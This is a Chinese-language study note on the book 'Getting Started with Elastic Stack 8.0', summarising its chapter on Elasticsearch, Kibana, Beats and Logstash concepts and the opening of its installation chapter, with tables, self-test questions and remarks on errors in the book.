---
title: Getting Started with Elastic Stack 8.0
source: "Getting Started with Elastic Stack 8.0.pdf"
author: "Asjad Athick"
tags:
  - 大数据/ELK
  - Elasticsearch/运维
  - Kibana/可视化
  - Logstash/ETL
  - Beats/采集
  - 可观测性
  - 安全/SIEM
  - 复习笔记
date: 2026-09-24
type: review-note
pages: 434
status: 精读完成
rating: 核心必复习
source_chars: 592451
---

# Getting Started with Elastic Stack 8.0

> [!abstract] 全书主线
> 一本书讲清三件事：**Elastic Stack 由哪些核心组件构成**（第 1-2 章）→ **每个组件怎么用**（第 3-9 章：**Elasticsearch** 索引/搜索/聚合/ILM/ML、**Beats** 采集、**Logstash** ETL、**Kibana** 可视化与告警、Elastic Agent/Fleet 统一接入）→ **怎么用它搭出三种解决方案**（第 10-13 章：搜索、可观测性、安全 SIEM/EDR，外加生产架构与高可用设计）。
> 贯穿全书的"隐藏主线"其实是**数据生命周期**：采集（Beats / Logstash / Elastic Agent）→ 处理（**Ingest Pipeline**）→ 存储与检索（**Elasticsearch** 分片/倒排索引）→ 洞察（聚合 / ML）→ 可视化与响应（**Kibana** / Watcher / Alerting）→ 老化与归档（**ILM** / 数据流 / 分层架构）。
>
> **作者立场**：这不是 API 参考手册，而是"**用最省事的方式把事做对**"的入门书——同一问题在 Elastic Stack 里往往有好几种解法，本书优先给出**当下的最佳实践**（如 8.0 起默认开启安全、用 Fleet 统一管理 Agent、用 data stream 管时序数据）。

> [!tip] 复习建议
> - 页码说明：本笔记括号里的 `pXX` 是**原书印刷页码**（PDF 页码 = 印刷页码 + 21）。
> - 优先级：第 3 章（分片/节点/查询 DSL）> 第 4 章（聚合 + **ILM** + **Ingest Pipeline**）> 第 7 章（Logstash 管道）> 第 13 章（生产架构）是四块硬骨头，必须能默写。
> - 第 2 章的安装命令、第 6 章的 `filebeat.yml`、第 7 章的 `logstash.conf` 建议照着敲一遍。

---

## 目录概览

| 篇 | 章 | 主题 | 印刷页 |
|---|---|---|---|
| Section 1 核心组件 | 第 1 章 | Introduction to the Elastic Stack | p3 |
| | 第 2 章 | Installing and Running the Elastic Stack | p27 |
| Section 2 使用 Elastic Stack | 第 3 章 | Indexing and Searching for Data | p67 |
| | 第 4 章 | Leveraging Insights and Managing Data on Elasticsearch | p113 |
| | 第 5 章 | Running Machine Learning Jobs on Elasticsearch | p151 |
| | 第 6 章 | Collecting and Shipping Data with Beats | p181 |
| | 第 7 章 | Using Logstash to Extract, Transform, and Load Data | p207 |
| | 第 8 章 | Interacting with Your Data on Kibana | p235 |
| | 第 9 章 | Managing Data Onboarding with Elastic Agent | p271 |
| Section 3 构建解决方案 | 第 10 章 | Building Search Experiences Using the Elastic Stack | p291 |
| | 第 11 章 | Observing Applications and Infrastructure | p322 |
| | 第 12 章 | Security Threat Detection and Response | p366 |
| | 第 13 章 | Architecting Workloads on the Elastic Stack | p407 |

---

## 前言 Preface（p16）

| 项目 | 内容 |
|---|---|
| 作者 | **Asjad Athick**（Elastic 安全专家，澳新地区客户架构） |
| 出版 | Packt Publishing，**2022 年 3 月**第一版，ISBN `978-1-80056-949-2` |
| 作序 | **Shay Banon**（Elasticsearch 创始人、Elastic CTO） |
| 目标读者 | 几乎零 Elastic Stack 经验，但要懂**基础 Linux/系统管理 + 简单脚本**；开发者/工程师/分析师 & 解决方案架构师 |
| 配套代码 | `https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0` |
| 书籍站点 | `https://www.elasticstackbook.com/` |
| 彩色插图 | `https://static.packt-cdn.com/downloads/9781800569492_ColorImages.pdf` |

> [!note] 序里的关键事实（p5-6，Shay Banon 原话）
> - Elasticsearch 于 **2009 年**开始编写。
> - 版本号为了**对齐各核心组件**，从 2/3 **直接跳到 5**——所以没有 ES 4.x。（这也是面试常问的冷知识。）
> - 演进路径：**Elasticsearch → ELK（Elasticsearch + Logstash + Kibana）→ Elastic Stack**（超出三个核心产品，开始覆盖解决方案）。
> - 定位：既是**端到端解决方案**（可观测性、安全），又是**可扩展的数据平台**——"对显而易见的需求好用，对不显而易见的需求足够灵活"。

> [!tip] 本书的"为什么"
> Elastic Stack 灵活性极高，**同一个问题有多种解法**；而官方参考文档聚焦"技术能力"，不聚焦"能构建什么解决方案"。本书补的就是**从能力到方案的这一段**。

---

## Section 1：核心组件（p22）

> [!abstract] 本篇主线
> 第 1 章回答"**这套东西是什么、什么时候该用/不该用**"，第 2 章回答"**怎么装起来跑起来**"。

### 第 1 章 Introduction to the Elastic Stack（p3）

> [!abstract] 本章主线
> 四个核心产品各解决**一个**通用数据问题 → 组合起来覆盖 search / observability / security 三大方案域。
> 本章末尾的**决策表**（Elasticsearch 什么时候不该用、Beats 还是 Logstash）是全章最有复习价值的部分。

#### 1.1 An overview of the Elastic Stack（p4）

| 组件 | 一句话定位 | 关键能力 |
|---|---|---|
| **Elasticsearch** | 全文搜索引擎 + 多用途数据存储 | 存储、搜索、在大数据量上算聚合 |
| **Kibana** | Elasticsearch 的 UI | 搜索、建可视化、**管理 ES**；并以 **app** 形式提供开箱即用的 search / security / observability 方案 |
| **Beats** | 轻量采集器 | 直接从端点、网络与基础设施设备、云 API 采集并发送到 Logstash 或 ES |
| **Logstash** | ETL 工具 | 从服务器日志、Beats、消息队列/流平台采集并**加工转换**后写入 ES |

> [!info] 建议复习原书图表：第 4 页 - 图 1.1 Components of the Elastic Stack
> 数据流的骨架是 **Beats / Logstash → Elasticsearch → Kibana**；
> 核心结论：每个组件**只解决一个通用问题**，这种"通用性（genericity）"使整栈**领域无关（domain-agnostic）**，才能在搜索、安全、可观测性三个完全不同的领域被复用。

> [!note] 典型落地路径（p5）
> 多数用户从**最简单的日志用例**起步：采集 → 解析 → 存进 ES → 做 dashboard 和告警。
> 进阶形态：①  Workplace Search（跨数据源统一检索）；② SIEM + ML 做异常用户/机器行为检测与威胁狩猎；③ 定位应用性能瓶颈；④ 监控基础设施日志/指标。

#### 1.2 The evolution of the Elastic Stack（p5）

**12 个里程碑**（建议按时间线记忆）：

| # | 事件 | 解决什么缺口 |
|---|---|---|
| 1 | **Compass** —— Java 的开源 OSEM（Object/Search Engine Mapping）框架，底层用 **Lucene** | Java 应用需要高性能全文检索 |
| 2 | Compass 因**可扩展性**问题被重写为分布式的 **Elasticsearch**，用 **HTTP + JSON 的 RESTful API** | 突破 Java 单语言限制，任何语言都能调 |
| 3 | **Logstash** 作为模块化工具被开发，用于采集/转换/发送日志，ES 是其目标系统之一 | 日志管道 |
| 4 | **Kibana** 写成，用 ES 的 REST API 做搜索与可视化 → 三者合称 **ELK Stack** | 没有 UI |
| 5 | Elastic 提供云上托管集群，**Elastic Cloud Enterprise（ECE）** 用于在本地/私有云编排 ES 部署 | 部署运维复杂度 |
| 6 | **Packetbeat** 采集网络包数据 → 演进为 **Beats** 项目（一组轻量 agent） | 采集端要轻量 |
| 7 | Elasticsearch 与 Kibana 增加**机器学习**能力，支撑异常检测 | 人工阈值不够用 |
| 8 | 加入 **APM**；Kibana 上 APM + Logs + Metrics + Uptime 四个 app 构成 **Observability** 方案 | 应用性能可视化 |
| 9 | Kibana 增加安全分析能力，即 **SIEM** app | 安全分析 |
| 10 | 专有特性集合 **X-Pack** 在 **Elastic 许可模型下开源** | 商业特性闭源 |
| 11 | 加入 **EDR**（Endpoint Detection and Response）；**EDR + SIEM = Security 方案** | 端点侧威胁 |
| 12 | 网站/应用/内容搜索开箱即用，即 **Enterprise Search** 方案 | 搜索产品化 |

> [!warning] 易错点：ELK ≠ Elastic Stack
> **ELK 只是历史叫法**（Elasticsearch + Logstash + Kibana）。今天的 Elastic Stack 还包含 **Beats、Elastic Agent、APM Server** 等，且按**解决方案**（Search / Observability / Security）组织。说"我们在用 ELK"在 8.0 时代已经不准确。

#### 1.3 A note about licensing（p6）

| 要点 | 说明 |
|---|---|
| 许可组合 | **Apache 2**、**Elastic License v2（ELv2）**、**SSPL** 三者混合 |
| 查证方式 | 每个产品 GitHub 仓库根目录的 `LICENSE.txt` |
| 学习成本 | **不需要付费许可**即可学习本书全部特性；安装后可激活**试用许可（trial license）**获得限时全功能访问 |
| 生产部署 | 参考 `https://www.elastic.co/subscriptions` |

> [!note] 本书约定
> 作者明确声明：除本节外，**全书不再讨论许可影响**，专注技术本身。

#### 1.4 What is Elasticsearch?（p7）

**为什么外界对 ES 的定义五花八门**（分布式搜索引擎 / 分析引擎 / 文档存储 / NoSQL 数据库）——因为它确实很灵活：

- 可以存 **JSON 文档**，可以有也可以没有**预定义 schema**（支持非结构化数据）
- 可以对文档值做**聚合**（算指标、分桶）
- 可以在大规模语料上做**相关性全文检索**

**ES 构建在 Apache Lucene 之上**。Lucene 是 Java 的高性能全文检索库，但**本身不是分布式的，也不管理资源/处理请求**。

> [!note] 核心考点：ES 在 Lucene 之上加了什么（p7）
> 1. **索引（index）**——把相关数据组织、分组的方法
> 2. **副本分片（replica shard）**——提升搜索性能 + 硬件故障时提供冗余
> 3. **线程池（thread pools）**——在服务于多种请求与集群任务时管理节点资源
> 4. **ILM（Index Lifecycle Management）与 data streams**——管理索引在集群上的大小与迁移
>
> 另外：ES 暴露 **JSON 格式的 RESTful API**，实现跨语言/跨技术栈互操作。

#### 1.5 When to use Elasticsearch（p8）

##### 1.5.1 Ingesting, storing, and searching through large volumes of data（p8）

**分片模型**（必背）：

- ES 是**水平可扩展**的数据存储，加节点即可增加资源。
- 每个节点可存**多个主分片（primary shard）**；每个分片可在其他节点上被复制为**副本分片（replica shard）**。
- **主分片处理读和写请求；副本分片只处理读请求。**

> [!info] 建议复习原书图表：第 8 页 - 图 1.2 Shards of data distributed across nodes
> 示例：3 个节点（node A/B/C）、2 个索引（index A/B）、**每个索引 2 主 2 副**；
> 核心结论：**主副分片交错分布在不同节点**，因此任意单节点宕机都不会同时丢掉一个分片的"主 + 全部副本"——这就是 ES 高可用的物理基础。

**"高吞吐摄入"的两种含义**：

1. **单个**索引/数据源的事件量极高（**EPS，Events Per Second**）
2. **一组**索引/数据源的**聚合**事件量极高

**长周期留存的成本控制**：把集群规划为 **hot / warm / cold** 数据层，数据在生命周期中可在**不同磁盘或 IOPS 规格的节点间迁移**，用更慢（更便宜）的盘装冷数据。

> [!note] 适合"大数据量"的典型场景（p9）
> - 集中式日志平台（应用日志、安全日志、事件日志、审计日志多源归集）
> - 来自大量设备的 **metrics / traces / telemetry**
> - 从大型文档库摄入数据或爬取大量网页

##### 1.5.2 Getting relevant search results from textual data（p9）

**倒排索引（inverted index）**：

| 对比 | 正排索引（index） | **倒排索引（inverted index）** |
|---|---|---|
| 类比 | 书的目录 | 书末尾的**索引页** |
| 结构 | 主题（文档） → 页码 | **词/term → 包含该词的页码列表** |
| 擅长 | 已知章节名，去找内容 | **已知检索词，找出所有相关页** |

- 文档摄入时，ES 对其中**非结构化文本做分析（analysis）提取 term**，term 存入倒排索引。
- 检索串同样先经分析提取 term，再去倒排索引查匹配项及其出现位置。
- **打分**：按 similarity module 为每个字段匹配算分，**默认使用 BM25 排序函数**（基于 **TF/IDF**）估算文档与查询的相关性。
- **结果合并**：默认用 **OR** 运算符 → 取**并集**；用 **AND** → 取**交集**。结果**按分数降序**排列。

> [!info] 建议复习原书图表：第 9-10 页 - 表 1.1 Visualization of an inverted index
> 以一组**食谱文档**为例展示倒排索引；
> 核心结论：倒排索引的行是 **term**、列/值是**出现该 term 的文档列表**——所以"给一个词找文档"是 O(1) 级查表，这是全文检索快、而关系型 `LIKE '%x%'` 慢的根本原因。

##### 1.5.3 Aggregating data（p10）

得益于**分布式**特性，ES 能快速聚合海量数据。两类聚合：

| 类型 | 作用 | 例子 |
|---|---|---|
| **Bucket aggregations** | 按字段值或值所在区间把文档**分组（及子分组）** | 按 `status` 分组、按时间区间分桶 |
| **Metrics aggregations** | 基于字段值**计算指标**，可对分桶结果再算 | `avg`、`min`、`max`、`count`、`cardinality` |

**Kibana** 大量使用聚合来做可视化。详见第 4 章。

##### 1.5.4 Acting on data in near real time（p11）

**近实时响应模式**：以预定义间隔**持续查询 ES** → 若查询返回结果 → 触发动作（通知 SRE、触发自动修复）。例子：业务关键服务的 uptime 数据入库后，查询"性能下降或宕机"的文档。
两种实现：**Watcher**（ES 侧）与 **Kibana alerting**。

##### 1.5.5 Working with unstructured/semi-structured data（p11）

- ES **不要求**预定义 schema（mapping）。
- mapping 可**动态**或**严格**配置，取决于灵活性与文档结构成熟度。
- **默认行为：ES 会根据已摄入文档动态更新 mapping**；字段无 mapping 时，ES 会**根据值猜测数据类型**。
- 提前配置 schema 的收益：**控制存储/内存消耗**，并提前规划数据的使用方式。

> [!warning] 易错点：动态映射是双刃剑
> 上手极快，但"**猜错类型**"会导致后续写入失败或字段无法聚合（例如第一次出现 `123` 被判为 `long`，后面来了 `"abc"` 直接报错）。生产环境应当用**显式 mapping 或 索引模板** 锁死。详见第 3 章。

#### 1.6 Architectural characteristics of Elasticsearch（p11）

> [!abstract] 六个架构特性
> 水平可扩展 / 高可用与弹性 / 可从灾难恢复 / 跨集群操作 / 安全 /（综上）生产可用。

##### 1.6.1 Horizontally scalable（p11）

加节点即可**近似线性**提升读写吞吐与存储容量；加节点**无需停机**；集群会**自动在节点间均匀重分配分片**（受 shard allocation filtering 规则约束）。

##### 1.6.2 Highly available and resilient（p11）

| 故障场景 | 集群行为 |
|---|---|
| 持有**主分片**的节点丢失 | 选一个**副本分片提升为主分片**，并在另一个节点上再分配一个副本 |
| 持有**副本分片**的节点丢失 | 副本分片被重新分配到集群中另一个节点 |

- 默认**每个主分片配置 1 个副本**，且分配在**不同节点**上。
- 分片重分配期间，索引与搜索请求**仍可被无缝处理**，客户端几乎无感知。
- **分片分配可感知节点属性**：例如部署在含 3 个可用区（AZ）的云 region 时，可配置副本**始终分配在与主分片不同的 AZ**（本地机房则可以是不同机柜），从而防护**区级故障**。

##### 1.6.3 Recoverable from disasters（p12）

- ES 支持持久存储/**快照（snapshot）**，快照可写入**传统文件系统**或**对象存储（如 AWS S3）**。
- 快照是**时间点副本**，必须按 **RPO（Recovery Point Objective）** 定期执行，才能构成有效的灾难恢复方案。

##### 1.6.4 Cross-cluster operations（p12）

| 特性 | 机制 | 用途 |
|---|---|---|
| **CCS（Cross-Cluster Search，跨集群搜索）** | 一个搜索请求可同时在本集群 + 一个或多个远程集群上执行；**各集群独立搜索自己的数据**，结果返回给**协调节点**合并成单一响应 | 多地域独立集群共享**统一检索能力** |
| **CCR（Cross-cluster replication，跨集群复制）** | **leader/follower 模型**：leader 索引的所有变更复制到 follower 索引 | 把数据复制到**离消费方更近**的地方以加速搜索；也用于**跨地域冗余** |

> [!info] 建议复习原书图表：第 13 页 - 图 1.3 How CCS requests are handled
> 核心结论：**本地节点并不 join 远程集群**——因此跨集群通信可容忍远高于集群内通信的网络延迟，这是 CCS 能在跨地域场景成立的前提。

> [!info] 建议复习原书图表：第 13 页 - 图 1.4 How CCR works
> 核心结论：复制是**单向的 leader → follower**，follower 用于本地快速读取，不是双向同步。

##### 1.6.5 Security（p14）

| 能力 | 实现 |
|---|---|
| **Encryption in transit** | **TLS** 加密节点间通信以及 REST API 请求 |
| **Access control：RBAC** | 用户 → 角色 → **权限列表（read/write/update）+ 权限适用的资源（如索引 `my-logs-1`）** |
| **Access control：ABAC** | 用**用户属性**（位置、安全许可、岗位）结合访问策略决定能做什么；**比 RBAC 更细粒度** |
| **Document security** | 角色可限定用户能访问索引中**哪一部分文档**。例：安全许可为 `baseline` 的员工只能访问 `classification` 字段为 `UNOFFICIAL` 或 `OFFICIAL` 的文档 |
| **Field security** | 角色可限定用户能访问文档中**哪些字段**。接上例：只允许查看以 `metadata-` 开头的字段 |
| **Authentication providers** | 除本地/native 认证外，支持 **Active Directory、LDAP、SAML、Kerberos**；**API keys** 用于系统账号与程序化访问 |

> [!warning] 易错点：ES 的 ACID 是"单请求级"的，不是"事务级"的
> ES **没有事务概念，不提供 ACID 事务**。但**单个请求**具备 ACID 属性（见 1.7.2）。不要把 ES 当数据库用事务。

#### 1.7 When Elasticsearch may not be the right tool（p15）

##### 1.7.1 Handling relational datasets（p15）

- ES **不是为关系型数据设计的**（不同于 MySQL）。
- ES 支持**简单关系**：**parent-child**（代价在**搜索时**）与 **nested**（代价在**索引时**）。
- 数据在 ES 上必须**反规范化（de-normalize）**——通过**复制或增加冗余字段**避免 join，以提升搜索与索引/更新性能。
- 若你需要数据库来**管理关系、跨关联数据强制一致性规则、维护规范化记录**，ES 可能不是合适的工具。

##### 1.7.2 Performing ACID transactions（p15）

| ACID | ES 在单请求级如何实现 |
|---|---|
| **Atomicity 原子性** | 写请求要么在**所有活跃分片**上成功，要么失败——**不存在部分成功** |
| **Consistency 一致性** | 写**主分片**，数据复制在返回成功响应**之前同步完成** → 写后所有分片上的读请求看到相同结果 |
| **Isolation 隔离性** | 并发写或更新（更新 = 删除 + 写入）可被成功处理而**互不干扰** |
| **Durability 持久性** | 文档写入后即使系统故障也会持久保存。写入**不会立即落盘到 Lucene segment**（Lucene commit 开销大），而是先写 **translog（事务日志）**并周期性 flush；若节点在 flush 前崩溃，**启动时从 translog 恢复**到 Lucene 索引 |

> [!note] Important Note（p16，原书强调）
> 在需要关系型数据或 ACID 事务的场景，**ES 常与传统 RDBMS（如 MySQL）搭配使用**：
> **RDBMS 作为 source of truth** 承接应用的写/更新 → 再通过 **Logstash** 等工具复制到 ES，用于**快速/相关性检索与可视化分析**。
> 这是最经典的"**读写分离 + 检索加速**"架构。

#### 1.8 Introducing Kibana（p16）

- Kibana 起初主要作为 ES 数据的**可视化工具**随栈发布，后来演进覆盖：**告警（alerting）、报表（reporting）、监控 Elastic Stack 组件、管理与运维 ES 集群**。
- 更重要的是：Kibana 提供 **Elastic Stack 各解决方案（solutions）的界面与功能**。
- Kibana 的功能按 **app（应用）** 组织；app 可以是**方案专属**的，也可以是**通用栈**的。
- 例子：**SIEM app**（安全）、Logs/Metrics/APM/Uptime（可观测性）、Dashboard/Discover/Canvas/Maps（通用）。

> [!tip] 记忆锚点
> "**Kibana = Elasticsearch 的 UI + 解决方案的门户**"。想判断某个能力属于哪个方案，直接看它在 Kibana 左侧导航里挂在哪个 app 下。

#### 1.9 Collecting and ingesting data（p17）

> [!note] Kibana app 的两分法（p16-17）
> | 类别 | 作用 | 例子 |
> |---|---|---|
> | **Solution-specific apps** | 为特定方案提供**开箱即用的定向体验** | **SIEM app**（安全分析师/威胁猎人防御攻击）、**APM app**（开发者与 SRE 观察应用、找性能瓶颈） |
> | **General / stack apps** | **强大但统一**的能力，跨所有方案（包括自建方案）通用 | **Discover、Visualize、Dashboard**；**Ingest Manager**（配置 Elastic Agent 采集任意数据，与方案无关） |
>
> Kibana 通常被视为核心组件，**即使集群不用于数据分析也常常安装**。

##### 1.9.1 Collecting data from across your environment using Beats（p17）

**为什么要在靠近源系统的地方采集**：现代环境里有用数据散落各处、技术栈新旧混杂 → **直接在源系统上/附近采集**再送到集中式日志或分析平台更合理。

**Beats 定义**：轻量应用（也称 **agent**），能采集多种类型数据并发送到 **Elasticsearch、Logstash 或 Kafka** 等目的地。

| Beat | 采集什么 |
|---|---|
| **Filebeat** | 日志数据 |
| **Metricbeat** | 指标数据 |
| **Packetbeat** | 解码并采集**网络包元数据** |
| **Heartbeat** | 系统/服务的 **uptime 与 latency** |
| **Auditbeat** | **OS 审计数据** |
| **Winlogbeat** | Windows **event / application / security 日志** |
| **Functionbeat** | 在**无服务器计算**（如 AWS Lambda）上运行采集 |

> [!warning] 原文笔误（p18）
> 原书 Winlogbeat 条目写作 "Collecting Windows event, **applicatio**, and security logs" —— `applicatio` 缺字母，应为 **application**。另：本书出版时 Beats 家族还有一种官方 Beat 未列入（如 journalbeat 已弃用），实际 8.0 官方 Beats 以 Elastic 文档为准。

**libbeat**：Beats 使用一个名为 **libbeat** 的开源库，它提供**配置 input 与 output 目的地的通用 API**；各 Beat 只需实现自己那类数据（日志、指标……）的采集逻辑。除官方 Beats 外还有大量**社区 Beat**。

###### Beats modules and the Elastic Common Schema（p18）

**统一数据模型（UDM）为什么重要**：数据摄入集中式日志平台后能否被最终用户**容易地消费**，取决于数据格式。企业通常两条路：

| 方案 | 做法 | 代价 / 缺点 |
|---|---|---|
| **强制日志标准** | 为公司内产出日志的应用规定 logging standard/specification | **实施、维护、扩展成本高**；源端 schema 变更会**意外影响下游**；UDM 本身会**快速演化**；多技术栈导致难以一致 |
| **用 ETL 工具转换** | 用 **Logstash** 之类**转换/重命名字段**以符合 UDM | 相对成功、**前期成本低**；但 (a) **parser 需要持续维护更新**；(b) 解析工作通常由**中央团队**承担，而不是自助/DevOps 模式 |

**ECS（Elastic Common Schema）** —— Elastic 定义的统一数据模型，相对自建 UDM 的优势：

1. **ECS 为字段设定 ES index mapping**。这很关键：**指标聚合与范围查询才能正确施加在数据上**。例：网络请求收到的字节数应映射为 **integer**，这样可视化才能对一段时间内的字节数求和；HTTP 状态码字段应映射为 **keyword**，这样可视化才能统计出现了多少次 500 错误。
2. **ECS 合规的数据可直接使用开箱即用的 dashboard、visualization、ML job、alert**；也能**与开源社区共享内容**。
3. **仍可扩展**：可按 ECS 规范的命名约定添加自定义/内部字段，**不必只用 ECS 定义的字段**。

**Beats modules**：能自动把各种支持数据源的日志和指标**转换为 ECS 合规 schema**，并附带开箱即用的 dashboard、ML job、alert。支持的 Filebeat / Metricbeat 模块清单见 **Elastic integration catalog**。

###### Onboarding and managing data sources at scale（p20）

- 管理大量 Beats agent 会带来**显著管理开销**；接入新数据源要改配置文件并**部署到正确的主机**。
- **Elastic Agent** = **单一、统一的 agent**，可采集 logs / metrics / uptime 数据；**底层编排核心 Beats**，但团队只需管理**一个 agent**。
- **Fleet Server + Fleet**：可**集中推送策略**控制数据采集、管理 agent 版本升级，**无需额外管理工作**。详见第 9 章。

##### 1.9.2 Centralized extraction and transformation and loading your data with Logstash（p20）

- Beats 设计上追求**轻量**（performance footprint 小），因此**不提供大量重processing、转换、富化能力** → 这块由 **Logstash** 补位。
- Logstash 是**通用 ETL 工具**：从任意数量的**源系统/通信协议**输入 → 经过一组 **filter**（可 mutate / add / enrich / remove 字段）→ 输出到**多个目标系统**。这套配置称为 **Logstash parser**。

##### 1.9.3 Deciding between using Beats and Logstash（p20）

**用 Beats 的场景**：

1. 需要从环境中**大量主机/系统**采集数据。例如：(a) 从数百台动态 web 服务器采集 web 日志；(b) 从 Kubernetes 等容器编排平台上大量微服务采集日志；(c) 从一组云上/本地 MySQL 实例采集指标。
2. **存在可用的 Beats module**。
3. 消费数据前**不需要大量转换/处理**。
4. 从 web 源消费且**单个 beat 实例无需考虑扩展/吞吐**。

**用 Logstash 的场景**：

1. 从**集中位置**消费大量数据（**file share、AWS S3、Kafka、AWS Kinesis**），且需要**能扩展摄入吞吐**。
2. 需要**大量转换**或解析复杂 schema/codec，特别是用**正则表达式或 Grok**。
3. 需要在**多个 Logstash 实例间做摄入负载均衡**。
4. **没有可用的 Beats module**。

> [!note] 原书提醒（p21）
> Beats agent 每个版本都在持续增强，**Logstash 与 Beats 的能力差距在最近几个版本里已大幅缩小**。
> 组织里**最常见**的做法其实是**两者一起用**：Beats 负责广覆盖采集，Logstash 负责集中式处理与转换。

#### 1.10 Running the Elastic Stack（p22）

选型的 5 个决定因素：

1. 是否要**自己管理** ES 运行的基础设施（或有严格监管/合规要求必须本地部署）
2. 是否需要**自动编排与部署**能力
3. 是否需要在**特定硬件类型**上运行（本地或云）
4. 集群**节点数**（即你需要管理的计算基础设施规模）
5. 组织内想消费的**不同 ES 集群数量**

> [!info] 建议复习原书图表：第 22 页 - 图 1.5 Orchestration options available for the Elastic Stack
> 核心结论：从 **standalone（全自管）→ ECE/ECK（自管基础设施但由 Elastic 编排）→ ESS（全托管 SaaS）**，**管理责任逐步上移**；选择哪一级本质是在"**控制力 vs 运维成本**"之间做取舍。

##### 1.10.1 Standalone deployments（p23）

- 运行在**你自己的基础设施**上，必须由你管理。**本书全部示例都跑在 standalone 部署上**，同样适用于 Elastic Cloud。
- **没有开箱即用的编排能力** → 大规模时**管理与升级困难**，团队通常需要自研工具或自动化。
- 大型生产部署建议考虑 **Elastic Cloud**。

##### 1.10.2 Elastic Cloud（p23）

| 产品 | 形态 | 说明 |
|---|---|---|
| **ESS（Elasticsearch Service）** | **SaaS** | 在**你选择的云厂商和 region** 上提供托管的 ES 与 Kibana 部署 |
| **ECE（Elastic Cloud Enterprise）** | **PaaS（自管理）** | 在**你自己的基础设施**（本地机房或你的公有云子网/VPC）上提供编排；**你需要自己供应基础设施并保证 ECE 组件可用** |
| **ECK（Elastic Cloud on Kubernetes）** | **PaaS** | 提供 **Kubernetes operator**，用**配置文件**部署、升级、变更 ES / Kibana / Beats |

#### 1.11 Solutions built on the stack（p24）

> [!note] 关键趋势
> 过去要靠用户自己基于核心组件造方案；最近几个版本 Elastic **直接提供开箱即用的方案**（本书写作时为 **Enterprise Search、Security、Observability**）。用户可以在其上继续搭建，或自建其他方案。

##### 1.11.1 Enterprise Search（p24）

| 产品 | 定位 | 要点 |
|---|---|---|
| **App Search** | 给开发者用的友好 API，索引与搜索数据 | 强调 **relevance（相关性）**、**tolerant（容错，容忍拼写错误 + 结果建议）**、**insightful（有洞察）** 的搜索 |
| **Site Search** | 给**公开网站**加搜索 | **SaaS**，自带 **web crawler** 发现并索引面向 Web 的内容；可用自带 API 自建前端，或用官方示例前端 |
| **Workplace Search** | 让**组织内部内容**可搜索 | 覆盖 email、即时消息、文档共享与协作工具、CRM、代码协作平台；**跨异构内部数据源统一搜索**提升团队生产力 |

##### 1.11.2 Security（p25）

- **SIEM**：让安全分析师**轻松分析与可视化数据**；自带**威胁狩猎（threat hunting）与调查工具**，以及**实现威胁检测与告警响应的框架**。SIEM app **依赖 ECS**，因此能处理各种数据——从 **Elastic Endpoint Security agent**、到各 Beats、到你自己的 **ECS 合规数据源**。
- **Endpoint Security**：**基于 agent** 的恶意软件**检测、预防与响应**能力，保护全网主机；同时**采集主机遥测**用于在 ES 与 SIEM app 上做可视化和更复杂的分析。

##### 1.11.3 Observability（p25）

由 Kibana 上 **Logs、Metrics、Uptime、APM** 四个 app 组成：

| App | 看什么 |
|---|---|
| **Logs** | 应用事件（trace/info/error 日志），可指示应用或平台的问题 |
| **Metrics** | 从应用或其组件获取的**测量值**画成图，帮工程师理解其运行的 workload |
| **Uptime** | 服务/端点的 **uptime 与 latency** 指标，发现可用性与健康问题 |
| **APM** | **埋点自定义应用代码**，采集**慢函数/子例程**与**使用模式**等可能导致性能下降或崩溃的数据 |

#### 1.12 Summary（p26）

> [!question] 第 1 章自测
> 1. 四个核心组件各自解决什么问题？`Elasticsearch / Kibana / Beats / Logstash` 一句话定位分别是什么？
> 2. ELK 与 Elastic Stack 的区别？ES 为什么从 2/3 跳到 5？
> 3. 主分片 vs 副本分片在读写上的区别？默认副本数是多少？
> 4. 倒排索引和正排索引的区别？默认打分函数是什么？
> 5. Bucket 与 Metrics 聚合的区别？各举 3 个 metrics 例子。
> 6. CCS 与 CCR 的区别？CCS 为什么能容忍高网络延迟？
> 7. RBAC 与 ABAC 的区别？Document security 与 Field security 的区别？
> 8. ES 为什么不提供 ACID 事务？单请求级 ACID 四性分别怎么实现？translog 的作用？
> 9. 什么时候该用 Beats、什么时候该用 Logstash？（各 4 条）
> 10. ECS 的三大好处？为什么字节数要映射为 integer、HTTP 状态码要映射为 keyword？
> 11. ESS / ECE / ECK 三者的形态差异？
> 12. Observability 由哪 4 个 app 组成？

---

### 第 2 章 Installing and Running the Elastic Stack（p27）

> [!abstract] 本章主线
> 五种让栈跑起来的路径：**手动安装**（Linux 包管理器 / 直接下载包）→ **Ansible 自动化** → **ECE 编排** → **ECK on Kubernetes** → **配置实验环境**。
> 核心考点是 **elasticsearch.yml / kibana.yml 的关键配置项**、**JVM heap 的一半内存原则**、以及 **systemd 与验证命令**。

> [!tip] 本章覆盖（p27-28）
> - 手动安装 Elasticsearch、Kibana、Logstash、Beats
> - 用 **Ansible** 自动化安装
> - 用 **ECE** 编排 ES 与 Kibana
> - 在 **Kubernetes** 上运行组件
> - 配置你的实验环境

#### 2.1 Technical requirements（p28）

| 要求 | 说明 |
|---|---|
| 云平台 | 建议有可供应计算实例与**托管 Kubernetes 集群**的云平台（多数厂商有 free tier） |
| **Ansible** | 安装指南 `https://docs.ansible.com/ansible/latest/installation_guide/intro_installation.html` |
| **kubectl** | 安装指南 `https://kubernetes.io/docs/tasks/tools/install-kubectl/` |
| 代码 | `https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0/tree/main/Chapter2` |

#### 2.2 Manual installation of the stack（p28）

- 组件可运行在 Linux 与 Windows；本书聚焦 **Linux**（Windows 见 `https://www.elastic.co/guide/en/elasticsearch/reference/8.0/zip-windows.html`）。
- 组件是**独立产品**，不提供任何编排或自动化能力。
- 支持的发行版：**CentOS、RHEL、Ubuntu、Debian**；版本与 OS 支持矩阵见 `https://www.elastic.co/support/matrix#matrix_os`。
- 组件常按架构/资源/性能需求安装在**专用主机**上（架构考量见第 13 章）。

> [!warning] 原文矛盾（p29 Note）
> 原书 Note 写："The commands in this chapter install Elastic Stack version **7.10.0**." —— 但本章实际命令用的全是 **8.0.0**（如 `elasticsearch-8.0.0-amd64.deb`），且 `curl localhost:9200` 的示例输出中 `"number":"8.0.0"`。
> **该 Note 是从 7.10 版沿用下来的残留，与正文命令矛盾**，按 8.0.0 为准。

##### 2.2.1 Installing on Linux（p29）

**为什么推荐用包管理器（RPM/Debian）**：包安装可**一致且可重复**，并自动落实最佳实践——

1. 创建 **systemd services**
2. 创建并配置**专用用户账号**来运行可执行文件
3. 在 **config 文件、keystore 文件、data 目录**上设置**正确的文件系统权限**

其他安装方式见 `https://www.elastic.co/downloads/`。

